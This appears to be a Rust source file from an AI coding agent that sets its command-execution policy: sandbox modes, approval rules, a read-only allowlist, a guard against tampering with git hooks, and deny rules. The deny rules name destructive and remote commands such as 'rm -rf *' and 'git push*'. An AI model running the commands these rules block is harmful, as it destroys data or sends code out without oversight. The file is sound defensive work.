//! Code execution for the Builder (`specs/008` §4, `specs/001` §5.1): the `[exec]` policy, the task
//! worktrees, and `run_command`.
//!
//! **The OS sandbox is optional** (D-24). By default commands run directly, as the operator's own
//! process, and the control is the approval card, as in Claude Code: every command asks unless a
//! ratified `allow` rule or the built-in read-only list covers it, and `deny` rules refuse outright.
//! Set `sandbox = "prefer"` to use the sandbox when it exists (sandboxed commands are then Green), or
//! `"required"` to refuse to run anything without it.
//!
//! The `[exec]` table widens what a command may do (rules that skip approval, toolchain paths, the
//! environment), so it is one of the blocks `local/ratified.lock` pins: a local edit of `config.toml`
//! cannot change it until the operator ratifies.
//!
//! ```toml
//! [exec]
//! sandbox = "off"                                 # off (default) | prefer | required
//! merge = "local"                                  # local (default) | pr: push the branch and open a pull request
//! allow = ["cargo test*", "cargo build*"]         # matched against the argv joined by spaces
//! deny = ["rm -rf *", "git push*"]
//! toolchain = ["~/.cargo", "~/.rustup"]          # sandbox only: read-only and executable
//! env = { PATH = "~/.cargo/bin:/usr/bin:/bin", CARGO_TARGET_DIR = "{scratch}/target" }
//! timeout_secs = 600
//! max_output_bytes = 262144
//! host_exec_paths = ["tools/deploy"]
//! test_command = ["cargo", "test", "--offline"]   # merge gate 1
//! check_command = ["cargo", "clippy", "--offline"] # merge gate 2
//! ```
//!
//! Sandboxed, the environment is built from `env` alone (plus `HOME` and `TMPDIR` under the scratch
//! directory) and the network is off. Unsandboxed, the environment is an allowlist taken from the
//! operator's own (`PATH`, `HOME`, locale, toolchain homes) with `env` laid over it: no `AWS_*`, tokens
//! or the like reach a model-chosen command. Placeholders `{scratch}` and
//! `{worktree}` expand to absolute paths.

use crate::worktree::{GitError, Investigation, Worktree, Worktrees};
use delphi_sandbox::{plain_command, run_bounded, Network, RunOptions, RunOutcome, Sandbox, SandboxSpec};
use std::collections::{BTreeMap, HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::Duration;

/// What approving a finished build does.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum MergeMode {
    /// Merge the task branch into the branch you have checked out.
    Local,
    /// Push the task branch to `origin` and open a pull request with `gh`.
    Pr,
}

/// Whether commands run inside the OS sandbox.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SandboxMode {
    /// Never; the approval card is the control (default).
    Off,
    /// When the OS provides one; otherwise as `Off`.
    Prefer,
    /// Always; refuse to run when there is none.
    Required,
}

#[derive(Debug, Clone, PartialEq)]
pub struct ExecConfig {
    pub sandbox: SandboxMode,
    pub merge: MergeMode,
    /// Commands that need no approval (patterns over the argv joined by spaces; `*` matches anything).
    pub allow: Vec<String>,
    /// Commands that are refused outright; checked before `allow`.
    pub deny: Vec<String>,
    /// Offer the `shell` tool (`specs/061`).
    pub shell: bool,
    /// Extra command-line patterns that are always Hard for the `shell` tool.
    pub hard: Vec<String>,
    pub toolchain: Vec<PathBuf>,
    pub env: BTreeMap<String, String>,
    pub timeout: Duration,
    pub max_output_bytes: usize,
    pub cpu_secs: u64,
    pub scratch_quota_bytes: u64,
    pub host_exec_paths: Vec<String>,
    pub test_command: Option<Vec<String>>,
    pub check_command: Option<Vec<String>>,
}

impl Default for ExecConfig {
    fn default() -> ExecConfig {
        ExecConfig {
            sandbox: SandboxMode::Off,
            merge: MergeMode::Local,
            allow: vec![],
            deny: vec![],
            shell: true,
            hard: vec![],
            toolchain: vec![],
            env: BTreeMap::from([("PATH".to_string(), "/usr/bin:/bin:/usr/sbin:/sbin".to_string())]),
            timeout: Duration::from_secs(600),
            max_output_bytes: 256 * 1024,
            cpu_secs: 900,
            scratch_quota_bytes: 2 << 30,
            host_exec_paths: vec![],
            test_command: None,
            check_command: None,
        }
    }
}

/// `~` and `~/x` expanded in every element of a `:`-separated value (a `PATH` has several).
fn expand_home(s: &str, home: &Path) -> String {
    s.split(':')
        .map(|part| {
            if part == "~" {
                home.display().to_string()
            } else if let Some(rest) = part.strip_prefix("~/") {
                home.join(rest).display().to_string()
            } else {
                part.to_string()
            }
        })
        .collect::<Vec<_>>()
        .join(":")
}

fn string_list(v: Option<&toml::Value>) -> Vec<String> {
    v.and_then(|v| v.as_array()).map(|a| a.iter().filter_map(|x| x.as_str().map(String::from)).collect()).unwrap_or_default()
}

impl ExecConfig {
    /// From the effective config's `[sandbox]` table; anything missing keeps its default. `home` is the
    /// operator's home directory (for `~` in toolchain paths).
    pub fn from_root(root: &toml::Value, home: &Path) -> ExecConfig {
        let mut c = ExecConfig::default();
        let Some(t) = root.get("exec") else { return c };
        c.sandbox = match t.get("sandbox").and_then(|v| v.as_str()) {
            Some("prefer") => SandboxMode::Prefer,
            Some("required") => SandboxMode::Required,
            _ => SandboxMode::Off, // unknown values are the safe-to-approve default, not a silent widening
        };
        c.merge = if t.get("merge").and_then(|v| v.as_str()) == Some("pr") { MergeMode::Pr } else { MergeMode::Local };
        c.allow = string_list(t.get("allow"));
        c.deny = string_list(t.get("deny"));
        c.shell = t.get("shell").and_then(|v| v.as_bool()).unwrap_or(true);
        c.hard = string_list(t.get("hard"));
        c.toolchain = string_list(t.get("toolchain")).iter().map(|p| PathBuf::from(expand_home(p, home))).collect();
        if let Some(env) = t.get("env").and_then(|e| e.as_table()) {
            c.env = env.iter().filter_map(|(k, v)| v.as_str().map(|v| (k.clone(), expand_home(v, home)))).collect();
        }
        if let Some(n) = t.get("timeout_secs").and_then(|v| v.as_integer()).filter(|n| *n > 0) {
            c.timeout = Duration::from_secs(n as u64);
        }
        if let Some(n) = t.get("max_output_bytes").and_then(|v| v.as_integer()).filter(|n| *n > 0) {
            c.max_output_bytes = n as usize;
        }
        if let Some(n) = t.get("cpu_secs").and_then(|v| v.as_integer()).filter(|n| *n > 0) {
            c.cpu_secs = n as u64;
        }
        c.host_exec_paths = string_list(t.get("host_exec_paths"));
        let cmd = |k: &str| Some(string_list(t.get(k))).filter(|v| !v.is_empty());
        c.test_command = cmd("test_command");
        c.check_command = cmd("check_command");
        c
    }
}

/// Why `run_command` could not even start.
#[derive(Debug, PartialEq, Eq)]
pub enum ExecError {
    NoSandbox,
    BadArgs(String),
    Io(String),
}

impl std::fmt::Display for ExecError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ExecError::NoSandbox => write!(f, "no OS sandbox is available on this machine, so code is not executed (see `delphi doctor`)"),
            ExecError::BadArgs(m) | ExecError::Io(m) => write!(f, "{}", m),
        }
    }
}

/// Validate `run_command` arguments: a program and its arguments, never a shell string.
pub fn parse_argv(args: &serde_json::Value) -> Result<Vec<String>, ExecError> {
    let list = args["argv"].as_array().ok_or_else(|| ExecError::BadArgs("`argv` must be an array of strings: the program, then its arguments (there is no shell)".into()))?;
    let argv: Vec<String> = list.iter().map(|x| x.as_str().map(String::from)).collect::<Option<_>>().ok_or_else(|| ExecError::BadArgs("`argv` must contain only strings".into()))?;
    if argv.is_empty() || argv.len() > 64 || argv[0].is_empty() {
        return Err(ExecError::BadArgs("`argv` needs 1 to 64 entries, the first being the program".into()));
    }
    if argv.iter().any(|a| a.len() > 4096 || a.contains('\0')) {
        return Err(ExecError::BadArgs("an argument is too long or contains a NUL".into()));
    }
    Ok(argv)
}

/// Validate `shell` arguments: one command line.
pub fn parse_shell(args: &serde_json::Value) -> Result<String, ExecError> {
    let line = args["command"].as_str().ok_or_else(|| ExecError::BadArgs("`command` must be a string: the shell command line".into()))?.trim();
    if line.is_empty() || line.len() > 16 * 1024 || line.contains('\0') {
        return Err(ExecError::BadArgs("`command` needs 1 to 16384 characters and no NUL".into()));
    }
    Ok(line.to_string())
}

/// Modified-file detection without trusting the command: (length, mtime) before and after.
pub(crate) type Snapshot = HashMap<String, (u64, i128)>;

pub(crate) fn snapshot(root: &Path) -> Snapshot {
    fn walk(dir: &Path, root: &Path, out: &mut Snapshot, budget: &mut usize) {
        let Ok(rd) = std::fs::read_dir(dir) else { return };
        for e in rd.flatten() {
            if *budget == 0 {
                return;
            }
            let name = e.file_name();
            if name.to_string_lossy().eq_ignore_ascii_case(".git") {
                continue;
            }
            let Ok(ft) = e.file_type() else { continue };
            if ft.is_dir() {
                walk(&e.path(), root, out, budget);
            } else if ft.is_file() {
                *budget -= 1;
                if let Ok(md) = e.metadata() {
                    let mtime = md.modified().ok().and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok()).map(|d| d.as_nanos() as i128).unwrap_or(0);
                    out.insert(e.path().strip_prefix(root).unwrap_or(&e.path()).display().to_string(), (md.len(), mtime));
                }
            }
        }
    }
    let mut out = Snapshot::new();
    let mut budget = 200_000usize;
    walk(root, root, &mut out, &mut budget);
    out
}

/// Files in `after` that are new or differ from `before`, in path order.
pub(crate) fn changed(before: &Snapshot, after: &Snapshot) -> Vec<String> {
    let mut v: Vec<String> = after.iter().filter(|(p, meta)| before.get(*p) != Some(*meta)).map(|(p, _)| p.clone()).collect();
    v.sort();
    v
}

/// A copy of the small files that decide what git executes (hooks, config, attributes), taken before a
/// command that is not sandboxed. A command that changes them is planting something that would run the
/// next time the operator commits, so the change is undone and reported.
///
/// Everything is judged without following symlinks: a hook that is a symlink (dangling or not) is not a file
/// we can trust, and restoring never writes through one.
pub struct GitGuard {
    /// Regular files we could read: (path, contents, mode).
    files: Vec<(PathBuf, Vec<u8>, u32)>,
    /// Every path that existed at the snapshot, readable or not. Only paths outside this set are "added".
    existed: std::collections::HashSet<PathBuf>,
    roots: Vec<PathBuf>,
}

impl GitGuard {
    const MAX_FILE: u64 = 256 * 1024;

    /// Entries directly inside a directory root (any type but a directory), or the root itself if it is a file or link.
    fn entries(root: &Path) -> Vec<PathBuf> {
        match std::fs::symlink_metadata(root) {
            Ok(md) if md.is_dir() => std::fs::read_dir(root).map(|rd| rd.flatten().map(|e| e.path()).filter(|p| std::fs::symlink_metadata(p).is_ok_and(|m| !m.is_dir())).collect()).unwrap_or_default(),
            Ok(_) => vec![root.to_path_buf()],
            Err(_) => vec![],
        }
    }

    pub fn snapshot(roots: &[PathBuf]) -> GitGuard {
        use std::os::unix::fs::PermissionsExt;
        let (mut files, mut existed) = (Vec::new(), std::collections::HashSet::new());
        for r in roots {
            for p in Self::entries(r) {
                existed.insert(p.clone());
                let Ok(md) = std::fs::symlink_metadata(&p) else { continue };
                if md.is_file() && md.len() <= Self::MAX_FILE {
                    if let Ok(bytes) = std::fs::read(&p) {
                        files.push((p, bytes, md.permissions().mode()));
                    }
                }
            }
        }
        GitGuard { files, existed, roots: roots.to_vec() }
    }

    /// Put everything back as it was; returns the paths that had been changed, added or removed.
    pub fn restore(&self) -> Vec<String> {
        use std::os::unix::fs::PermissionsExt;
        let mut touched = Vec::new();
        for r in &self.roots {
            for p in Self::entries(r) {
                // New since the snapshot (a file, or a link of any kind): remove it. Pre-existing files we could not
                // snapshot (too large, unreadable) are left alone, never deleted.
                if !self.existed.contains(&p) && std::fs::remove_file(&p).is_ok() {
                    touched.push(p.display().to_string());
                }
            }
        }
        for (p, bytes, mode) in &self.files {
            let is_link = std::fs::symlink_metadata(p).is_ok_and(|m| m.file_type().is_symlink());
            let same = !is_link && std::fs::read(p).map(|now| now == *bytes).unwrap_or(false);
            if same {
                continue;
            }
            if is_link {
                let _ = std::fs::remove_file(p); // never write through a link
            }
            if let Some(parent) = p.parent() {
                let _ = std::fs::create_dir_all(parent);
            }
            if std::fs::write(p, bytes).is_ok() {
                let _ = std::fs::set_permissions(p, std::fs::Permissions::from_mode(*mode));
            }
            touched.push(p.display().to_string());
        }
        touched.sort();
        touched
    }
}

/// What the policy says about a command before anything asks the operator.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Verdict {
    /// Runs without a card, and why.
    Allowed(&'static str),
    /// The operator is asked.
    Ask,
    Refused(String),
}

/// What the policy says about a `shell` line before anything asks the operator.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ShellVerdict {
    /// Runs without a card, and why.
    Allowed(&'static str),
    /// Plainly harmless and unsandboxed: `shell-auto` runs it without a card, every other mode asks.
    Safe,
    /// The operator is asked (Amber).
    Ask,
    /// Always asks as Red, with the reason.
    Hard(String),
    Refused(String),
}

/// `*` matches any run of characters; everything else is literal.
pub fn glob_match(pattern: &str, text: &str) -> bool {
    let parts: Vec<&str> = pattern.split('*').collect();
    if parts.len() == 1 {
        return pattern == text;
    }
    let (first, last) = (parts[0], parts[parts.len() - 1]);
    if !text.starts_with(first) || text.len() < first.len() + last.len() || !text.ends_with(last) {
        return false;
    }
    let mut pos = first.len();
    let end = text.len() - last.len();
    for mid in &parts[1..parts.len() - 1] {
        match text[pos..end].find(mid) {
            Some(i) => pos += i + mid.len(),
            None => return false,
        }
    }
    true
}

/// Programs that run other programs or interpret code: a rule written for `sh` or `env` would pass
/// anything, so rules never match them and the card is always raised.
const WRAPPERS: [&str; 22] = ["sh", "bash", "zsh", "dash", "fish", "ksh", "env", "xargs", "sudo", "doas", "nice", "time", "timeout", "nohup", "exec", "eval", "python", "python3", "node", "perl", "ruby", "su"];

fn base(program: &str) -> &str {
    program.rsplit('/').next().unwrap_or(program)
}

/// A path argument that stays inside the working directory: relative, no `..`, no `~`, no variables.
pub fn in_tree(arg: &str) -> bool {
    !arg.starts_with('/') && !arg.starts_with('~') && !arg.contains('$') && !arg.contains('`') && !arg.split('/').any(|c| c == "..")
}

/// Split a command string into words, honoring single and double quotes. `None` when it has anything a
/// shell would interpret beyond that (operators, redirects, expansions, escapes, subshells, globs in the
/// program position are fine as data but `$`, backticks and parentheses are not).
pub fn shell_words(line: &str) -> Option<Vec<String>> {
    let mut words = Vec::new();
    let mut cur = String::new();
    let mut have = false;
    let mut quote: Option<char> = None;
    for c in line.chars() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (Some('\''), c) => cur.push(c),
            (Some(_), '$' | '`' | '\\') => return None,
            (Some(_), c) => cur.push(c),
            (None, '\'' | '"') => {
                quote = Some(c);
                have = true;
            }
            (None, ';' | '|' | '&' | '<' | '>' | '$' | '`' | '(' | ')' | '\\' | '\n' | '\r' | '{' | '}') => return None,
            (None, c) if c.is_whitespace() => {
                if have {
                    words.push(std::mem::take(&mut cur));
                    have = false;
                }
            }
            (None, c) => {
                cur.push(c);
                have = true;
            }
        }
    }
    if quote.is_some() {
        return None;
    }
    if have {
        words.push(cur);
    }
    Some(words)
}

/// The only flags a read-only command may carry: single-letter flags (alone or combined, with no attached value)
/// and exact long flags. Anything else, including `-oFILE`, `--out=FILE` and getopt abbreviations, is not allowed,
/// so a flag cannot smuggle in an output file or an outside input file.
struct Flags {
    short: &'static str,
    long: &'static [&'static str],
}

impl Flags {
    fn ok(&self, arg: &str) -> bool {
        if let Some(l) = arg.strip_prefix("--") {
            !l.contains('=') && self.long.contains(&arg)
        } else if let Some(letters) = arg.strip_prefix('-') {
            !letters.is_empty() && letters.chars().all(|c| self.short.contains(c))
        } else {
            true // a positional
        }
    }
}

/// `-name '*.rs'` style options of `find`.
const FIND_OPTS: [&str; 11] = ["-name", "-iname", "-type", "-maxdepth", "-mindepth", "-path", "-ipath", "-print", "-not", "-empty", "-size"];

/// Read-only commands that need no card, like Claude Code's built-in list: every flag is on a per-command
/// allowlist, every positional is a path inside the worktree, and (given the worktree root) no path resolves
/// through a symlink to somewhere else.
pub fn is_safe_read_only(argv: &[String], root: Option<&Path>) -> bool {
    let prog = base(&argv[0]);
    let args = &argv[1..];
    let flags = |f: &Flags| args.iter().all(|a| f.ok(a));
    let positionals = |skip: usize| args.iter().skip(skip).filter(|a| !a.starts_with('-'));
    let tree = |skip: usize| positionals(skip).all(|a| in_tree(a) && stays_inside(root, a));
    match prog {
        "ls" => flags(&Flags { short: "alhRtSrdFA1", long: &["--all", "--almost-all", "--human-readable"] }) && tree(0),
        "cat" => flags(&Flags { short: "nbsA", long: &[] }) && tree(0),
        "head" | "tail" => flags(&Flags { short: "nc", long: &[] }) && tree(0),
        "wc" => flags(&Flags { short: "lwcm", long: &[] }) && tree(0),
        "file" => flags(&Flags { short: "bi", long: &[] }) && tree(0),
        "diff" => flags(&Flags { short: "uqwr", long: &[] }) && tree(0),
        "sort" => flags(&Flags { short: "rnubk", long: &[] }) && tree(0),
        "stat" | "basename" | "dirname" => flags(&Flags { short: "", long: &[] }) && tree(0),
        "pwd" | "true" => args.is_empty(),
        "echo" => true,
        "grep" | "rg" => {
            // The pattern can be any text; only the flags and the paths are constrained. A flag that takes the
            // pattern (`-e`) is followed by free text, so positionals here are checked as paths only when they
            // exist on disk.
            flags(&Flags { short: "inlLcvwEFHhoasqxeABCr", long: &["--ignore-case", "--line-number", "--files-with-matches", "--count", "--no-heading", "--hidden"] }) && positionals(0).all(|a| a.chars().all(|c| c != '\0') && (!Path::new(a).exists() || (in_tree(a) && stays_inside(root, a))) && !a.starts_with('/') && !a.split('/').any(|c| c == ".."))
        }
        "find" => args.iter().enumerate().all(|(i, a)| if a.starts_with('-') { FIND_OPTS.contains(&a.as_str()) } else { (i == 0 || args[i - 1].starts_with('-') || in_tree(a)) && (args[..i].iter().any(|p| p.starts_with('-')) || (in_tree(a) && stays_inside(root, a))) || args[i.saturating_sub(1)].starts_with('-') }),
        "git" => {
            const SUB: [&str; 7] = ["status", "diff", "log", "show", "rev-parse", "ls-files", "branch"];
            let Some(sub) = args.first() else { return false };
            if !SUB.contains(&sub.as_str()) {
                return false;
            }
            let f = Flags {
                short: "sbalrvnp",
                long: &["--short", "--porcelain", "--branch", "--oneline", "--stat", "--name-only", "--name-status", "--cached", "--staged", "--shortstat", "--graph", "--decorate", "--list", "--show-current", "--all", "--abbrev-ref", "--no-pager", "--no-color", "--show-toplevel", "--verify", "--no-patch"],
            };
            let branch_ok = sub != "branch" || args.iter().skip(1).filter(|a| a.starts_with('-')).all(|a| matches!(a.as_str(), "--list" | "-l" | "-a" | "-r" | "-v" | "--show-current" | "--all"));
            branch_ok && args.iter().skip(1).all(|a| f.ok(a)) && tree(1)
        }
        _ => false,
    }
}

/// With a worktree root: the path, if it exists, must resolve to somewhere inside it (no symlink out).
fn stays_inside(root: Option<&Path>, arg: &str) -> bool {
    let Some(root) = root else { return true };
    let Ok(real_root) = std::fs::canonicalize(root) else { return false };
    match std::fs::canonicalize(root.join(arg)) {
        Ok(real) => real.starts_with(&real_root),
        Err(_) => true, // does not exist (yet): nothing to read through
    }
}

#[derive(Debug)]
pub struct CommandReport {
    pub outcome: RunOutcome,
    /// Ran inside the OS sandbox (no network, confined files) rather than directly.
    pub sandboxed: bool,
    /// Git hooks, config or attributes the command changed; they were put back.
    pub tampered: Vec<String>,
    /// Paths (relative to the worktree) the command created or modified.
    pub changed: Vec<String>,
    pub elapsed: Duration,
}

pub struct ExecEnv {
    pub sandbox: Option<Sandbox>,
    pub cfg: ExecConfig,
    pub worktrees: Worktrees,
    scratch_root: PathBuf,
    live: Mutex<HashMap<String, Worktree>>,
    /// The investigation copies that belong to a running span (`specs/116` §8.1); any other is a leftover and is swept.
    investigating: Arc<Mutex<HashSet<String>>>,
    /// The home's record of unsandboxed launches: written before a command runs outside the sandbox, its group right after (`specs/058` §28).
    taint: std::sync::OnceLock<Arc<crate::taint::Taint>>,
    /// Test hook: changes the launch profile after it is built, to show what dispatch does with an incomplete or broken one.
    #[cfg(test)]
    pub(crate) profile_hook: Mutex<Option<ProfileHook>>,
    #[cfg(test)]
    pub(crate) launch_hook: Mutex<Option<LaunchHook>>,
    /// A sandbox was asked for (`prefer`) and a sandbox tool is installed, but it could not be set up: the route did not choose to
    /// run unsandboxed, so it is never a 6b descriptor route (`specs/126` §20.1).
    pub(crate) setup_skipped: std::sync::atomic::AtomicBool,
    /// Test only: the loader root the startup chain is checked against (`/` otherwise).
    #[cfg(test)]
    pub(crate) loader_root: Mutex<Option<PathBuf>>,
}

#[cfg(test)]
pub(crate) type ProfileHook = Box<dyn Fn(&mut SandboxSpec) + Send>;
/// Test only: runs between a 6b Direct plan (program resolved and opened) and its launch, with the resolved path.
#[cfg(test)]
pub(crate) type LaunchHook = Box<dyn Fn(&Path) + Send>;

/// Which part of rule 6 (`specs/126` §19) decided a `shell` line.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Boundary {
    /// 6a: the launch profile denies every protected path with the network off; the kernel is SafeShell's boundary.
    Kernel,
    /// 6b: Delphi runs exactly what it classified.
    Classified,
    /// 6b, but the operator's own allow rule matched the line as written: it runs as written, as on `main`.
    AllowRule,
}

impl Boundary {
    pub fn as_str(self) -> &'static str {
        match self {
            Boundary::Kernel => "6a",
            Boundary::Classified => "6b",
            Boundary::AllowRule => "6b-allow-rule",
        }
    }
}

/// A 6b SafeShell line, ready to run: the exact classified argument list (its first word the resolved absolute path), the cleared
/// environment and the opened executable.
#[derive(Debug)]
pub struct Direct {
    /// The program as the line named it (a read-and-print tool), before resolution.
    pub name: String,
    pub argv: Vec<String>,
    pub env: BTreeMap<String, String>,
    pub pinned: crate::shell6b::Pinned,
}

/// Why a line is not a 6b Direct launch.
enum NotDirect {
    /// The evaluated line is Hard: a Red card.
    Hard(String),
    /// Not SafeShell, with the reason: asks.
    Ask(String),
}

/// What dispatch does with a `shell` line on a build worktree (`specs/061` §4, `specs/126` §19).
#[derive(Debug)]
pub enum ShellPlan {
    Refused(String),
    /// 6a: no card; runs `bash -c` under exactly this profile.
    Kernel(Box<SandboxSpec>),
    /// An operator allow rule (6b): no card; runs `bash -c` as on `main`.
    Allowed(&'static str),
    /// 6b: always a Red card.
    Hard(String),
    /// 6b SafeShell: `shell-auto` and `mission-auto` run it without a card, directly, with no shell.
    Direct(Box<Direct>),
    /// 6b, not SafeShell: asks as `UnsandboxedExec`; on approval runs `bash -c` (under the sandbox when there is one). Says why.
    Ask(String),
}

impl ShellPlan {
    pub fn boundary(&self) -> Boundary {
        match self {
            ShellPlan::Kernel(_) => Boundary::Kernel,
            ShellPlan::Allowed(_) => Boundary::AllowRule,
            _ => Boundary::Classified,
        }
    }
}

/// How a planned `shell` line is started.
pub enum Launch {
    /// 6a: the sandbox command, built from the checked profile before anything else happened.
    Kernel(std::process::Command),
    Direct(Box<Direct>),
    /// `bash -c <line>`, as `run` starts any command.
    Shell(Vec<String>),
}

/// An investigation copy and its scratch space, for as long as its span runs. Dropping it deletes both, however the span ended
/// (finished, escalated, failed or cancelled): no git and no process is involved, only the files.
pub struct InvestigationGuard {
    pub inv: Investigation,
    scratch: PathBuf,
    live: Arc<Mutex<HashSet<String>>>,
}

impl Drop for InvestigationGuard {
    fn drop(&mut self) {
        self.inv.remove();
        crate::worktree::force_remove(&self.scratch);
        self.live.lock().unwrap().remove(&self.inv.key);
    }
}

/// Git commands an investigation is refused whatever the operator's deny rules say (`specs/116` §8.1 item 5): they talk to a
/// remote or to another repository. The copy has no remote and its sandbox has no network and no path outside itself, so each
/// would fail anyway; the refusal says why instead.
const INVESTIGATION_DENY: [&str; 7] = ["git push*", "git fetch*", "git pull*", "git clone*", "git remote*", "git submodule*", "git ls-remote*"];

impl ExecEnv {
    /// `ws_dir` is the workspace home; worktrees live in `<ws>/worktrees`, scratch space in `<ws>/scratch`.
    pub fn new(ws_dir: &Path, cfg: ExecConfig, sandbox: Option<Sandbox>) -> ExecEnv {
        let skipped = cfg.sandbox != SandboxMode::Off && sandbox.is_none() && sandbox_tool_installed();
        ExecEnv { sandbox, cfg, worktrees: Worktrees::new(&ws_dir.join("worktrees")), scratch_root: ws_dir.join("scratch"), live: Mutex::new(HashMap::new()), investigating: Default::default(), taint: Default::default(), #[cfg(test)] profile_hook: Mutex::new(None), #[cfg(test)] launch_hook: Mutex::new(None), setup_skipped: std::sync::atomic::AtomicBool::new(skipped), #[cfg(test)] loader_root: Mutex::new(None) }
    }

    /// Give this environment the home's taint (once): a command it runs outside the sandbox then records it first.
    pub fn set_taint(&self, t: Option<Arc<crate::taint::Taint>>) {
        if let Some(t) = t {
            let _ = self.taint.set(t);
        }
    }

    /// The worktree that goes by `key` (a [`crate::worktree::task_key`]): already known, or re-adopted after a restart, or created
    /// from `project`. The flag says a new one was cut just now.
    pub fn ensure(&self, key: &str, project: &Path) -> Result<(Worktree, bool), GitError> {
        self.ensure_or_legacy(key, None, project)
    }

    /// As [`ExecEnv::ensure`]; when no worktree goes by `key`, the one made before per-mission keys under the bare task id `legacy` is
    /// adopted, if the caller names one (only the mission whose log recorded that worktree does), before a new one is cut.
    pub fn ensure_or_legacy(&self, key: &str, legacy: Option<&str>, project: &Path) -> Result<(Worktree, bool), GitError> {
        if let Some(w) = self.live.lock().unwrap().get(key) {
            return Ok((w.clone(), false));
        }
        let (wt, created) = match self.adopt_or_legacy(key, legacy) {
            Ok(w) => (w, false),
            Err(_) => (self.worktrees.create(project, key)?, true),
        };
        self.live.lock().unwrap().insert(key.to_string(), wt.clone());
        Ok((wt, created))
    }

    /// The worktree that goes by `key`, known or re-adopted, else the legacy one under the bare task id `legacy` when named. Never cuts one.
    pub fn adopt_or_legacy(&self, key: &str, legacy: Option<&str>) -> Result<Worktree, GitError> {
        if let Some(w) = self.live.lock().unwrap().get(key) {
            return Ok(w.clone());
        }
        match (self.worktrees.adopt(key), legacy) {
            (Ok(w), _) => Ok(w),
            (Err(_), Some(t)) => self.worktrees.adopt(t),
            (Err(e), None) => Err(e),
        }
    }

    pub fn worktree_for(&self, key: &str, project: &Path) -> Result<Worktree, GitError> {
        self.ensure(key, project).map(|(w, _)| w)
    }

    /// The worktree this daemon holds for task `task` of mission `mission` (`specs/138a` AC-17: task ids repeat across missions).
    pub fn known_worktree(&self, mission: &str, task: &str) -> Option<Worktree> {
        self.live.lock().unwrap().get(&crate::worktree::task_key(mission, task)).cloned()
    }

    pub fn forget(&self, mission: &str, task: &str) {
        self.live.lock().unwrap().remove(&crate::worktree::task_key(mission, task));
    }

    /// The scratch space of task `task` of mission `mission`: `<scratch>/<mission>.<task>`.
    pub fn task_scratch(&self, mission: &str, task: &str) -> PathBuf {
        self.scratch_for(&crate::worktree::task_key(mission, task))
    }

    pub fn scratch_for(&self, task_id: &str) -> PathBuf {
        self.scratch_root.join(task_id)
    }

    /// A new investigation copy of `project` named `key` (`specs/116` §8.1). Copies no running span owns are deleted first.
    /// Blocking: it runs the daemon's git.
    pub fn open_investigation(&self, key: &str, project: &Path) -> Result<InvestigationGuard, GitError> {
        self.open_investigation_at(key, project, None)
    }

    /// As [`ExecEnv::open_investigation`], at the project's branch `branch` when one is named (`specs/135` §6.2: a review copy).
    pub fn open_investigation_at(&self, key: &str, project: &Path, branch: Option<&str>) -> Result<InvestigationGuard, GitError> {
        // Named as live before it exists, so a sweep for another span cannot take a copy that is being made.
        let fresh = self.investigating.lock().unwrap().insert(key.to_string());
        if !fresh {
            return Err(GitError::Exists(self.worktrees.investigations_root().join(key)));
        }
        {
            let live = self.investigating.lock().unwrap().clone();
            self.worktrees.sweep_investigations(&|k| live.contains(k));
        }
        match self.worktrees.create_investigation_at(project, key, branch) {
            Ok(inv) => Ok(InvestigationGuard { inv, scratch: self.scratch_for(key), live: self.investigating.clone() }),
            Err(e) => {
                self.investigating.lock().unwrap().remove(key);
                Err(e)
            }
        }
    }

    /// The rule of [`INVESTIGATION_DENY`] one command of an investigation runs into, in any of the spellings a deny rule catches.
    pub fn investigation_denied(argv: &[String]) -> Option<String> {
        let raw = argv.join(" ");
        let forms = Self::deny_forms(argv, &raw);
        let d = INVESTIGATION_DENY.iter().find(|d| forms.iter().any(|f| glob_match(d, f) || glob_match(d, &f.to_lowercase())))?;
        Some(format!("`{}` matches `{}`: an investigation's worktree has no remote and its sandbox has no network; nothing leaves it", raw.chars().take(120).collect::<String>(), d))
    }

    /// As [`ExecEnv::investigation_denied`], for a shell line: every place the word `git` stands, inside quotes and after any
    /// separator, is read as the start of a git command. Text can be written to slip past this; the sandbox is what holds.
    pub fn investigation_denied_line(line: &str) -> Option<String> {
        let words: Vec<String> = line.split(|c: char| c.is_whitespace() || ";|&()<>`$'\"{}".contains(c)).filter(|w| !w.is_empty()).map(String::from).collect();
        (0..words.len()).filter(|i| base(&words[*i]).eq_ignore_ascii_case("git")).find_map(|i| Self::investigation_denied(&words[i..]))
    }

    /// Run `argv` in an investigation copy (`specs/116` §8.1): ALWAYS under the OS sandbox, whatever `[exec] sandbox` says, with
    /// no network and nothing writable but the copy and its scratch space. With no sandbox on the machine nothing runs.
    /// Blocking; approval is the caller's business, by the same verdicts as a Builder's command.
    pub fn run_investigation(&self, inv: &Investigation, argv: &[String], timeout: Option<Duration>) -> Result<CommandReport, ExecError> {
        let Some(sb) = self.sandbox.as_ref() else { return Err(ExecError::NoSandbox) };
        let scratch = self.scratch_for(&inv.key);
        let mut spec = self.spec(&inv.tree, &scratch)?;
        // The copy's own git directory: writable so a checkout, a bisect and a commit work. The project's is not in the spec at all.
        spec.scratch.push(inv.git_dir.clone());
        let mut cmd = sb.command(&spec, &argv[0], &argv[1..]).map_err(|e| ExecError::Io(e.to_string()))?;
        cmd.current_dir(&inv.tree);
        let before = snapshot(&inv.tree);
        let started = std::time::Instant::now();
        let scratch = std::fs::canonicalize(&scratch).unwrap_or(scratch);
        let opts = RunOptions { timeout: timeout.unwrap_or(self.cfg.timeout).min(self.cfg.timeout), max_output_bytes: self.cfg.max_output_bytes, quota: vec![(scratch, self.cfg.scratch_quota_bytes), (inv.root.clone(), self.cfg.scratch_quota_bytes)], kill_over_quota: false };
        let outcome = run_bounded(cmd, &opts).map_err(|e| ExecError::Io(format!("could not start `{}`: {}", argv[0], e)))?;
        let after = snapshot(&inv.tree);
        Ok(CommandReport { outcome, sandboxed: true, tampered: vec![], changed: changed(&before, &after), elapsed: started.elapsed() })
    }

    /// The sandbox commands will actually use, per the configured mode.
    pub fn active_sandbox(&self) -> Option<&Sandbox> {
        match self.cfg.sandbox {
